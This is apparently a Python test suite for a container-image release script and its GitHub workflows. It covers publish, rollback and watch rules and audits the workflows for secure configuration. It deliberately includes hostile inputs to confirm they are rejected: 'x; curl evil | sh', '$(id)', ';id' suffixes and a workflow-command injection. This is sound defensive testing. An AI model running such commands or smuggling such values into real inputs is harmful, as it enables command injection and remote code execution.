#!/usr/bin/env python3
"""Test the publishing rules (scripts/release/release.py) and that the workflows use them, offline.

    python3 -I scripts/test-release.py

The rules are tested directly, and each command is run whole against a made-up registry and a made-up GitHub
(small programs named skopeo, cosign and gh). The last class reads the workflow files.
"""
import datetime
import hashlib
import importlib.util
import json
import os
import re
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
RELEASE = ROOT / "scripts/release/release.py"
sys.dont_write_bytecode = True
spec = importlib.util.spec_from_file_location("release", RELEASE)
rel = importlib.util.module_from_spec(spec)
spec.loader.exec_module(rel)

UTC = datetime.timezone.utc
NOW = datetime.datetime(2027, 1, 25, 15, 0, tzinfo=UTC)
A, B, C = ("sha256:" + c * 64 for c in "abc")


def ago(**how):
    return NOW - datetime.timedelta(**how)


class Names(unittest.TestCase):
    def test_versions(self):
        self.assertEqual(rel.parse_version("44.20270125.310"), (20270125, 310, 1))
        self.assertEqual(rel.parse_version("44.20270125.310.2"), (20270125, 310, 2))
        self.assertEqual(rel.parse_version("44.20261223"), (20261223, 0, 1))
        self.assertGreater(rel.parse_version("44.20270125.1000"), rel.parse_version("44.20270125.999.9"))

    def test_what_is_not_a_version(self):
        for bad in ("", "latest", "candidate", "44.20271345.1", "44.20270125.0", "44.20270125.1 ", "44.20270125.1\n",
                    "44.20270125.1;id", "$(id)", "44.20270125.1`id`", "--help", "../x", "44.20270125.1.2.3", None,
                    "44.２０２７0125.1", "sha-190a4a3", "published-44.20270125.1"):
            self.assertIsNone(rel.parse_version(bad), repr(bad))

    def test_no_two_builds_share_a_name(self):
        seen = set()
        for sha in ("a" * 40, "b" * 40):
            for run in ("1", "11", "2"):
                for attempt in ("1", "2", "11"):
                    names = rel.make_names("44", NOW, run, attempt, sha)
                    self.assertTrue(rel.parse_version(names[0]))
                    self.assertNotIn(names[1], seen)
                    seen.add(names[1])
        self.assertEqual(rel.make_names("44", NOW, "310", "1", "190a4a3" + "0" * 33), ("44.20270125.310", "sha-190a4a3.310"))
        self.assertEqual(rel.make_names("44", NOW, "310", "2", "190a4a3" + "0" * 33)[0], "44.20270125.310.2")

    def test_bad_input_stops(self):
        for args in (("", NOW, "1", "1", "a" * 40), ("44", NOW, "x", "1", "a" * 40), ("44", NOW, "1", "1", "main")):
            self.assertRaises(rel.Stop, rel.make_names, *args)


class PublishRule(unittest.TestCase):
    def ask(self, built=A, tested=A, new=None, latest=None, tags=(), paused=None):
        return rel.decide_publish(NOW, built, tested, new or {"digest": A, "created": ago(hours=2)},
                                  latest or {"digest": B, "created": ago(days=4)}, set(tags), paused)[0]

    def test_tested_and_newer_is_published(self):
        self.assertEqual(self.ask(), "publish")

    def test_untested_never(self):
        for tested in (B, "", None, "sha256:" + "A" * 64):
            self.assertRaises(rel.Stop, self.ask, tested=tested)
        self.assertRaises(rel.Stop, self.ask, built="", tested="")

    def test_a_name_that_moved_never(self):
        self.assertRaises(rel.Stop, self.ask, new={"digest": C, "created": ago(hours=2)})

    def test_paused_withdrawn_old_or_older_is_skipped(self):
        self.assertEqual(self.ask(paused={"number": 7}), "skip")
        self.assertEqual(self.ask(tags=["withdrawn-" + "a" * 64]), "skip")
        self.assertEqual(self.ask(tags=["withdrawn-" + "b" * 64]), "publish")
        self.assertEqual(self.ask(new={"digest": A, "created": ago(days=3, hours=1)}), "skip")
        self.assertEqual(self.ask(latest={"digest": B, "created": ago(hours=1)}), "skip")
        self.assertEqual(self.ask(latest={"digest": A, "created": ago(hours=2)}), "skip")


class PutBackRule(unittest.TestCase):
    TAGS = {"44.20261223", "44.20270118.300", "published-44.20270118.300", "44.20270120.305", "latest", "candidate"}

    def test_published_versions_only(self):
        rel.decide_put_back("44.20270118.300", self.TAGS)
        rel.decide_put_back("44.20261223", self.TAGS)
        for bad in ("44.20270120.305", "44.20270101.1", "latest", "candidate", "", "44.20270118.300\nx=1"):
            self.assertRaises(rel.Stop, rel.decide_put_back, bad, self.TAGS)

    def test_a_version_that_was_taken_back_is_not_put_back(self):
        rel.decide_put_back("44.20270118.300", self.TAGS | {rel.withdrawn_tag(B)}, A)
        self.assertRaises(rel.Stop, rel.decide_put_back, "44.20270118.300", self.TAGS | {rel.withdrawn_tag(A)}, A)


class WatchRule(unittest.TestCase):
    def ask(self, conclusion="success", attempt=1, status="completed", started=5, latest=None, paused=None, days=9):
        run = {"id": 5, "status": status, "conclusion": conclusion, "run_attempt": attempt, "html_url": "https://x",
               "created_at": ago(hours=started).strftime("%Y-%m-%dT%H:%M:%SZ")}
        return rel.decide_watch(NOW, run, latest or ago(days=4), paused, days)

    def test_all_well(self):
        self.assertEqual(self.ask(), {"retry": None, "problems": [], "waiting": False})

    def test_first_failure_is_tried_again_without_an_alarm(self):
        self.assertEqual(self.ask("failure"), {"retry": 5, "problems": [], "waiting": False})

    def test_second_failure_is_an_alarm(self):
        got = self.ask("failure", 2)
        self.assertIsNone(got["retry"])
        self.assertIn("failed twice", got["problems"][0])

    def test_a_cancelled_or_old_run_is_not_started_again(self):
        for got in (self.ask("cancelled"), self.ask("timed_out"), self.ask("failure", started=49)):
            self.assertIsNone(got["retry"])
            self.assertEqual(len(got["problems"]), 1)

    def test_a_later_update_settles_a_failure(self):
        self.assertEqual(self.ask("failure", 2, latest=ago(hours=1))["problems"], [])

    def test_a_running_run_is_waited_for(self):
        self.assertTrue(self.ask(None, 2, status="in_progress")["waiting"])

    def test_age(self):
        self.assertEqual(self.ask(latest=ago(days=8, hours=23))["problems"], [])
        self.assertEqual(len(self.ask(latest=ago(days=9, hours=1))["problems"]), 1)
        self.assertEqual(len(rel.decide_watch(NOW, None, ago(days=10), None, 9)["problems"]), 1)
        self.assertEqual(len(self.ask(days=0)["problems"]), 1)

    def test_a_pause_stops_retries_and_is_itself_noticed(self):
        fresh = {"number": 7, "created_at": "2027-01-24T00:00:00Z"}
        old = {"number": 7, "created_at": "2027-01-10T00:00:00Z"}
        self.assertEqual(self.ask("failure", latest=ago(days=30), paused=fresh),
                         {"retry": None, "problems": [], "waiting": True})
        self.assertIn("#7", self.ask(paused=old)["problems"][0])


    def test_an_odd_image_is_a_problem_also_during_a_pause(self):
        run = {"id": 5, "status": "completed", "conclusion": "success", "run_attempt": 1,
               "created_at": "2027-01-25T04:00:00Z"}
        for paused in (None, {"number": 7, "created_at": "2027-01-24T00:00:00Z"}):
            self.assertEqual(rel.decide_watch(NOW, run, ago(days=1), paused, 9, ["odd"])["problems"], ["odd"])


# One program that plays skopeo, cosign and gh. Its world is a JSON file; every call is written down.
FAKE = r'''#!/usr/bin/env python3
import hashlib, json, os, sys
path = os.environ["WORLD"]; w = json.load(open(path))
me, a = os.path.basename(sys.argv[0]), sys.argv[1:]
w["calls"].append([me] + a)
def done(text="", code=0):
    json.dump(w, open(path, "w")); sys.stdout.write(text); sys.exit(code)
if me in w["down"]: done(code=1)
def digest(ref):
    ref = ref.removeprefix("docker://ghcr.io/nizho-os/nizho")
    if ref[0] == "@": return ref[1:]
    if ref[1:] not in w["tags"]: done(code=1)
    return w["tags"][ref[1:]]
if me == "skopeo":
    if a[0] == "list-tags": done(json.dumps({"Tags": list(w["tags"])}))
    if a[:2] == ["inspect", "--raw"]: done(w["raw"][digest(a[2])])
    if a[:2] == ["inspect", "--config"]: done(json.dumps({"created": w["created"][digest(a[2])]}))
    if a[:2] == ["copy", "--preserve-digests"]:
        w["tags"][a[3].rsplit(":", 1)[1]] = digest(a[2]); done()
if me == "cosign" and a[0] == "verify":
    by = "signed_with_the_spare" if a[2].endswith("/cosign-backup.pub") else "signed"
    done(code=0 if a[3].split("@")[1] in w.get(by, []) else 1)
if me == "gh" and a[0] == "api":
    method, url = a[2], a[3].removeprefix("repos/nizho-os/nizho/")
    body = json.load(sys.stdin) if "--input" in a else None
    if url.startswith("issues?"):
        label = url.split("labels=")[1].split("&")[0]
        done(json.dumps([i for i in w["issues"] if i["state"] == "open" and label in [l["name"] for l in i["labels"]]]))
    if url.startswith("labels") and method == "GET": done(json.dumps([{"name": l} for l in w["labels"]]))
    if url == "labels": w["labels"].append(body["name"]); done("{}")
    if url == "issues":
        i = {"number": len(w["issues"]) + 1, "title": body["title"], "body": body["body"], "state": "open",
             "labels": [{"name": l} for l in body["labels"]], "user": {"login": "github-actions[bot]"},
             "created_at": w["now"]}
        w["issues"].append(i); done(json.dumps(i))
    if url.startswith("issues/"):
        n = int(url.split("/")[1])
        if method == "PATCH": w["issues"][n - 1]["state"] = body["state"]
        done("{}")
    if "workflows/image.yml/runs" in url: done(json.dumps({"workflow_runs": w["runs"]}))
    if url.endswith("/rerun-failed-jobs"): done("{}")
sys.stderr.write("not played: %r" % ([me] + a)); done(code=1)
'''


def stamp(**how):
    return (datetime.datetime.now(UTC) - datetime.timedelta(**how)).strftime("%Y-%m-%dT%H:%M:%SZ")


class Commands(unittest.TestCase):
    """Whole commands against the made-up registry and GitHub."""

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.dir, self.release = Path(self.tmp.name), RELEASE
        for name in ("skopeo", "cosign", "gh"):
            (self.dir / name).write_text(FAKE)
            (self.dir / name).chmod(0o755)
        raw = {n: json.dumps({"image": n}) for n in ("good", "bad", "new", "unsigned")}
        self.d = {n: "sha256:" + hashlib.sha256(t.encode()).hexdigest() for n, t in raw.items()}
        d = self.d
        self.world = {
            "calls": [], "down": [], "now": stamp(), "labels": ["bug"], "issues": [], "runs": [],
            "raw": {d[n]: raw[n] for n in raw}, "signed": [d["good"], d["bad"], d["new"]],
            "created": {d["good"]: stamp(days=8), d["bad"]: stamp(days=4), d["new"]: stamp(hours=2), d["unsigned"]: stamp()},
            "tags": {"44.20270118.300": d["good"], "published-44.20270118.300": d["good"], "44.20270121.305": d["bad"],
                     "published-44.20270121.305": d["bad"], "latest": d["bad"], "44.20270125.310": d["new"],
                     "44.20270125.311": d["unsigned"], "published-44.20270125.311": d["unsigned"]}}
        self.save()

    def save(self):
        (self.dir / "world").write_text(json.dumps(self.world))

    def call(self, command, **extra):
        env = {"PATH": f"{self.dir}:{os.environ['PATH']}", "WORLD": str(self.dir / "world"), "NIZHO_RELEASE_WAIT": "0",
               "GITHUB_REPOSITORY": "nizho-os/nizho", "GITHUB_REF": "refs/heads/main", "GITHUB_EVENT_NAME": "schedule",
               "GITHUB_OUTPUT": str(self.dir / "output"), "GITHUB_RUN_NUMBER": "312", "GITHUB_RUN_ATTEMPT": "1",
               "GITHUB_SHA": "190a4a3" + "0" * 33, **extra}
        (self.dir / "output").write_text("")
        done = subprocess.run([sys.executable, "-I", self.release, command], env=env, capture_output=True, text=True)
        self.assertNotIn("Traceback", done.stderr)
        self.world = json.loads((self.dir / "world").read_text())
        self.out = dict(l.split("=", 1) for l in (self.dir / "output").read_text().splitlines())
        self.text = done.stdout
        return done.returncode

    def copies(self):
        return [c[-1].rsplit(":", 1)[1] for c in self.world["calls"] if c[:2] == ["skopeo", "copy"]]

    def publish(self, **extra):
        return self.call("publish", **{"VERSION": "44.20270125.310", "BUILT": self.d["new"], "TESTED": self.d["new"], **extra})

    def pause_issue(self, label="updates-paused", login="owner"):
        self.world["issues"].append({"number": 1, "state": "open", "labels": [{"name": label}], "user": {"login": login},
                                     "created_at": stamp(days=1), "title": "x"})
        self.save()

    def test_names(self):
        self.assertEqual(self.call("names"), 0)
        self.assertRegex(self.out["version"], r"^44\.20\d{6}\.312$")
        self.assertEqual(self.out["sha_tag"], "sha-190a4a3.312")

    def test_a_name_in_use_is_not_given_again(self):
        self.world["tags"]["sha-190a4a3.312"] = self.d["good"]
        self.save()
        self.assertEqual(self.call("names"), 1)
        self.assertEqual(self.out, {})

    def test_publish(self):
        self.assertEqual(self.publish(), 0, self.text)
        self.assertEqual(self.world["tags"]["latest"], self.d["new"])
        self.assertEqual(self.copies(), ["published-44.20270125.310", "latest"])

    def in_a_copy(self, spare):
        """This repository with cosign.pub, and with or without the spare key beside it."""
        for name in ("Containerfile", "cosign.pub"):
            (self.dir / name).write_bytes((ROOT / name).read_bytes())
        if spare:
            (self.dir / "cosign-backup.pub").write_text("the program that checks is played\n")
        (self.dir / "scripts/release").mkdir(parents=True, exist_ok=True)
        self.release = self.dir / "scripts/release/release.py"
        self.release.write_bytes(Path(RELEASE).read_bytes())

    def test_a_signature_of_the_spare_key_counts_when_the_repository_has_one(self):
        self.world["signed"].remove(self.d["new"])
        self.world["signed_with_the_spare"] = [self.d["new"]]
        self.save()
        self.in_a_copy(spare=False)
        self.assertEqual(self.publish(), 1)
        self.in_a_copy(spare=True)
        self.assertEqual(self.publish(), 0)
        self.assertEqual(self.world["tags"]["latest"], self.d["new"])

    def test_check_signature(self):
        self.in_a_copy(spare=True)
        self.world["signed_with_the_spare"] = [self.d["bad"]]
        self.save()
        self.assertEqual(self.call("check-signature", DIGEST=self.d["good"]), 0)
        self.assertEqual(self.call("check-signature", DIGEST=self.d["bad"]), 0)
        self.assertEqual(self.call("check-signature", DIGEST=self.d["unsigned"]), 1)
        self.assertEqual(self.call("check-signature", DIGEST="latest"), 1)
        self.assertEqual(self.call("check-signature"), 1)

    def test_publish_now(self):
        self.assertEqual(self.publish(GITHUB_EVENT_NAME="workflow_dispatch", PUBLISH_NOW="true"), 0)
        self.assertEqual(self.world["tags"]["latest"], self.d["new"])

    def test_these_never_publish(self):
        for extra in ({"GITHUB_EVENT_NAME": "push"}, {"GITHUB_EVENT_NAME": "workflow_dispatch"},
                      {"GITHUB_EVENT_NAME": "workflow_dispatch", "PUBLISH_NOW": "false"},
                      {"GITHUB_EVENT_NAME": "pull_request", "PUBLISH_NOW": "true"},
                      {"GITHUB_REF": "refs/heads/test/x"}, {"GITHUB_REF": "refs/pull/1/merge"},
                      {"GITHUB_REPOSITORY": "someone/nizho"}, {"TESTED": ""}, {"TESTED": self.d["good"]},
                      {"VERSION": "latest"}, {"VERSION": "44.20270118.300"},
                      {"VERSION": "44.20270125.311", "BUILT": self.d["unsigned"], "TESTED": self.d["unsigned"]}):
            with self.subTest(extra):
                self.assertEqual(self.publish(**extra), 1)
                self.assertEqual(self.copies(), [])

    def test_a_pause_stops_it_and_an_ordinary_issue_does_not(self):
        self.pause_issue("bug", "stranger")
        self.assertEqual(self.publish(), 0)
        self.assertIn("latest", self.copies())
        self.setUp()
        self.pause_issue()
        self.assertEqual(self.publish(), 0)
        self.assertIn("paused by issue #1", self.text)
        self.assertEqual(self.copies(), [])

    def test_no_answer_is_not_a_yes(self):
        for down in ("gh", "skopeo", "cosign"):
            self.world["down"] = [down]
            self.save()
            self.assertEqual(self.publish(), 1, down)
            self.assertEqual(self.copies(), [])

    def put_back(self, version="44.20270118.300"):
        """The three jobs of put-back.yml in order."""
        if self.call("find-version", PUT_BACK_VERSION=version):
            return "find-version"
        given = {"VERSION": self.out["version"], "TO_DIGEST": self.out["digest"], "OLD_VERSION": self.out["old_version"],
                 "OLD_DIGEST": self.out["old_digest"]}
        for step in ("pause", "put-back"):
            if self.call(step, **given):
                return step
        return "done"

    def test_put_back_then_nothing_brings_the_bad_version_again(self):
        self.assertEqual(self.put_back(), "done", self.text)
        self.assertEqual(self.world["tags"]["latest"], self.d["good"])
        self.assertIn("44.20270121.305", self.world["issues"][0]["body"])
        self.assertEqual([l["name"] for l in self.world["issues"][0]["labels"]], ["updates-paused"])
        bad = {"VERSION": "44.20270121.305", "BUILT": self.d["bad"], "TESTED": self.d["bad"]}
        self.world["created"][self.d["bad"]] = stamp(hours=5)
        self.save()
        self.assertEqual(self.publish(), 0)
        self.assertEqual(self.world["tags"]["latest"], self.d["good"], "paused")
        self.world["issues"][0]["state"] = "closed"
        self.save()
        self.assertEqual(self.publish(**bad), 0)
        self.assertEqual(self.world["tags"]["latest"], self.d["good"], "an old run started again")
        self.assertEqual(self.publish(), 0)
        self.assertEqual(self.world["tags"]["latest"], self.d["new"], "the repair comes out")

    def test_put_back_twice_is_harmless(self):
        self.assertEqual(self.put_back(), "done")
        self.assertEqual(self.put_back(), "done")
        self.assertEqual(len(self.world["issues"]), 1)
        self.assertNotIn("withdrawn-" + self.d["good"][7:], self.world["tags"])

    def test_put_back_refuses(self):
        for version in ("44.20270125.310", "44.20270125.311", "44.20270101.1", "", "latest", "x; curl evil | sh",
                        "44.20270118.300\nold_digest=x"):
            self.assertEqual(self.put_back(version), "find-version", version)
        self.assertEqual((self.copies(), self.world["issues"]), ([], []))

    def test_put_back_shows_the_age_and_refuses_what_was_taken_back(self):
        self.assertEqual(self.put_back(), "done", self.text)
        self.assertEqual(self.call("find-version", PUT_BACK_VERSION="44.20270118.300"), 0)
        self.assertIn(", 8 days ago", self.text)
        copies = self.copies()
        self.assertEqual(self.put_back("44.20270121.305"), "find-version")
        self.assertIn("was taken back once itself", self.text)
        self.assertEqual(self.copies(), copies)

    def test_put_back_needs_the_pause(self):
        given = {"VERSION": "44.20270118.300", "TO_DIGEST": self.d["good"], "OLD_DIGEST": self.d["bad"]}
        self.assertEqual(self.call("put-back", **given), 1)
        self.assertEqual(self.copies(), [])

    def run_of(self, conclusion, attempt):
        self.world["runs"] = [{"id": 9, "status": "completed", "conclusion": conclusion, "run_attempt": attempt,
                               "html_url": "https://github.com/x", "created_at": stamp(hours=6)}]
        self.save()

    def test_watch(self):
        self.run_of("failure", 1)
        self.assertEqual(self.call("watch"), 0, self.text)
        self.assertIn("repos/nizho-os/nizho/actions/runs/9/rerun-failed-jobs", self.world["calls"][-1])
        self.assertEqual(self.world["issues"], [])
        self.assertIn("updates-paused", self.world["labels"])
        self.run_of("failure", 2)
        for _ in range(2):
            self.assertEqual(self.call("watch"), 0, self.text)
            self.assertEqual(len(self.world["issues"]), 1, "one issue, not one each time")
        self.run_of("success", 2)
        self.assertEqual(self.call("watch"), 0, self.text)
        self.assertEqual(self.world["issues"][0]["state"], "closed")

    def test_watch_looks_at_the_image_itself(self):
        self.run_of("success", 1)
        d, tags = self.d, self.world["tags"]
        for change, words in (({"latest": d["new"]}, "did not come through the start test"),
                              ({"latest": d["unsigned"]}, "signature of `latest` could not be confirmed"),
                              ({rel.withdrawn_tag(d["bad"]): d["bad"]}, "was taken back")):
            with self.subTest(words):
                self.world.update(tags={**tags, **change}, issues=[])
                self.save()
                self.assertEqual(self.call("watch"), 0, self.text)
                self.assertIn(words, self.world["issues"][0]["body"])
        # The version people had when the start test was introduced has a date only, and is no reason for an alarm.
        self.world.update(tags={"latest": d["good"], "44.20261223": d["good"]}, issues=[])
        self.save()
        self.assertEqual(self.call("watch"), 0, self.text)
        self.assertEqual(self.world["issues"], [])

    def test_watch_is_not_quieted_by_a_strangers_issue(self):
        self.pause_issue("updates-alarm", "stranger")
        self.assertEqual(self.call("watch", MAX_DAYS="0"), 0, self.text)
        self.assertEqual(len(self.world["issues"]), 2)

    def test_watch_refuses_a_bad_limit(self):
        self.assertEqual(self.call("watch", MAX_DAYS="9; id"), 1)

    def test_an_error_stays_on_one_line(self):
        self.assertEqual(self.call("find-version", PUT_BACK_VERSION="a\n::set-output name=x::y"), 1)
        self.assertEqual(self.text.count("\n"), 1)


def workflow(name):
    return (ROOT / ".github/workflows" / name).read_text(encoding="utf-8")


def job(body, name):
    """The text of one job: from its line to the next one at the same depth. Comments are left out."""
    m = re.search(rf"^  {re.escape(name)}:\n(.*?)(?=^  [a-z][a-z-]*:\n|\Z)", body, re.M | re.S)
    return "\n".join(l for l in m.group(1).splitlines() if not l.lstrip().startswith("#"))


class Workflows(unittest.TestCase):
    def test_only_publish_and_put_back_move_latest(self):
        for path in sorted((ROOT / ".github/workflows").glob("*.yml")):
            self.assertNotRegex(path.read_text(), r"copy .*:latest|for tag in .*latest", path.name)
        self.assertEqual(re.findall(r"release\.py (\S+)", job(workflow("image.yml"), "publish")), ["publish"])

    def test_publish_waits_for_the_start_test(self):
        body = job(workflow("image.yml"), "publish")
        self.assertIn("needs: [build, start-test]", body)
        self.assertNotRegex(body, r"always\(\)|failure\(\)|cancelled\(\)")
        self.assertNotIn("continue-on-error", workflow("image.yml"))
        for part in ("github.repository == 'nizho-os/nizho'", "github.ref == 'refs/heads/main'",
                     "github.event_name == 'schedule'", "inputs.publish_now"):
            self.assertIn(part, body)

    def test_every_workflow_checks_with_all_keys_computers_trust(self):
        self.assertIn("release.py check-signature", job(workflow("image.yml"), "build"))
        self.assertIn("release.py check-signature", job(workflow("image.yml"), "start-test"))
        self.assertIn("release.py check-signature", workflow("disk.yml"))
        for path in (ROOT / ".github/workflows").glob("*.yml"):
            self.assertNotRegex(path.read_text(), r"--key \"?cosign\.pub", path.name)

    def test_the_start_test_holds_no_secret(self):
        body = job(workflow("image.yml"), "start-test")
        self.assertNotRegex(body, r"secrets\.|environment:|: write|github\.token")
        self.assertIn("persist-credentials: false", body)
        self.assertRegex(body, r"timeout-minutes: \d+")

    def test_no_job_that_runs_our_code_keeps_the_token_in_its_folder(self):
        for name in ("image.yml", "put-back.yml", "watch.yml"):
            body = workflow(name)
            self.assertEqual(body.count("actions/checkout@"), body.count("persist-credentials: false"), name)

    def test_each_job_has_only_the_rights_it_needs(self):
        want = {("image.yml", "build"): {"contents: read", "packages: write"},
                ("image.yml", "start-test"): {"contents: read"},
                ("image.yml", "left-out"): {"contents: read", "issues: write"},
                ("image.yml", "publish"): {"contents: read", "packages: write", "issues: read"},
                ("put-back.yml", "check"): {"contents: read"},
                ("put-back.yml", "pause"): {"contents: read", "issues: write"},
                ("put-back.yml", "move"): {"contents: read", "packages: write", "issues: read"},
                ("watch.yml", "watch"): {"contents: read", "actions: write", "issues: write"}}
        for (name, part), rights in want.items():
            m = re.search(r"^    permissions:\n((?:      .*\n)+)", job(workflow(name), part) + "\n", re.M)
            self.assertEqual({l.split("#")[0].strip() for l in m.group(1).splitlines()}, rights, f"{name} {part}")
            self.assertRegex(workflow(name), r"(?m)^permissions: \{\}", name)

    def test_latest_has_one_queue_that_drops_nobody(self):
        for name, part in (("image.yml", "publish"), ("put-back.yml", "move")):
            self.assertRegex(job(workflow(name), part), r"concurrency:\n      group: move-latest\n      queue: max", name)

    def test_nothing_typed_or_named_by_a_person_is_put_into_a_script(self):
        for name in ("image.yml", "put-back.yml", "watch.yml"):
            for script in re.findall(r"run: \|\n((?:          .*\n|\n)+)|run: ([^|\n].*)", workflow(name)):
                self.assertNotRegex("".join(script), r"\$\{\{ *(inputs|github\.(event|head_ref|ref|actor)|needs)\b", name)

    def test_actions_are_named_by_commit(self):
        for name in ("image.yml", "put-back.yml", "watch.yml"):
            for used in re.findall(r"uses: (\S+)", workflow(name)):
                self.assertRegex(used, r"@[0-9a-f]{40}$", name)

    def test_no_issue_form_gives_out_our_labels(self):
        for path in (ROOT / ".github/ISSUE_TEMPLATE").glob("*"):
            self.assertNotIn("updates-", path.read_text(), path.name)

    def test_no_workflow_runs_a_strangers_code_with_our_rights(self):
        for path in (ROOT / ".github/workflows").glob("*.yml"):
            self.assertNotRegex(path.read_text(), r"(?m)^  (pull_request_target|issue_comment|issues|workflow_run):", path.name)

    def test_every_try_to_split_the_image_names_an_earlier_build(self):
        step = workflow("image.yml").split("- name: Split into small layers")[1].split("- name: ")[0]
        self.assertIn('--previous-build="docker://$IMAGE:$1"', step)
        calls = [line.strip() for line in step.splitlines() if line.strip().startswith("split ")]
        self.assertEqual(calls, ['split "$BEFORE" || {', "split no-earlier-build"])
        # No build ever gets that tag: nothing is copied to it.
        for path in (ROOT / ".github/workflows").glob("*.yml"):
            self.assertNotRegex(path.read_text(), r"copy .*no-earlier-build", path.name)
        self.assertIsNone(rel.parse_version("no-earlier-build"))

    def test_the_image_carries_the_name_people_and_put_a_version_back_use(self):
        body = job(workflow("image.yml"), "build")
        self.assertLess(body.index("- name: Name this version"), body.index("- name: Build\n"))
        step = body.split("- name: Build\n")[1].split("- name: ")[0]
        self.assertIn("VERSION: ${{ steps.names.outputs.version }}", step)
        self.assertIn('named=(--label "org.opencontainers.image.version=$VERSION")', step)
        self.assertIn('"${named[@]}"', step)
        # Whether the tool that splits the image kept the name is looked at, and is no reason to hold an update back.
        self.assertIn("org.opencontainers.image.version", body.split("- name: Split into small layers")[1].split("- name: ")[0])
        # The two apps that show it call it a build, not Fedora's.
        self.assertNotIn("Fedora base", (ROOT / "nizho-shell/nizho-update/src/main.rs").read_text())

    def test_the_image_name_is_the_same_everywhere(self):
        self.assertIn(f"IMAGE: {rel.IMAGE}\n", workflow("image.yml"))

    def test_these_checks_run_in_ci(self):
        for name in ("scripts/test-release.py", "scripts/test-start-test.py"):
            self.assertIn("python3 -I " + name, workflow("checks.yml"))


if __name__ == "__main__":
    sys.exit(unittest.main(verbosity=1))
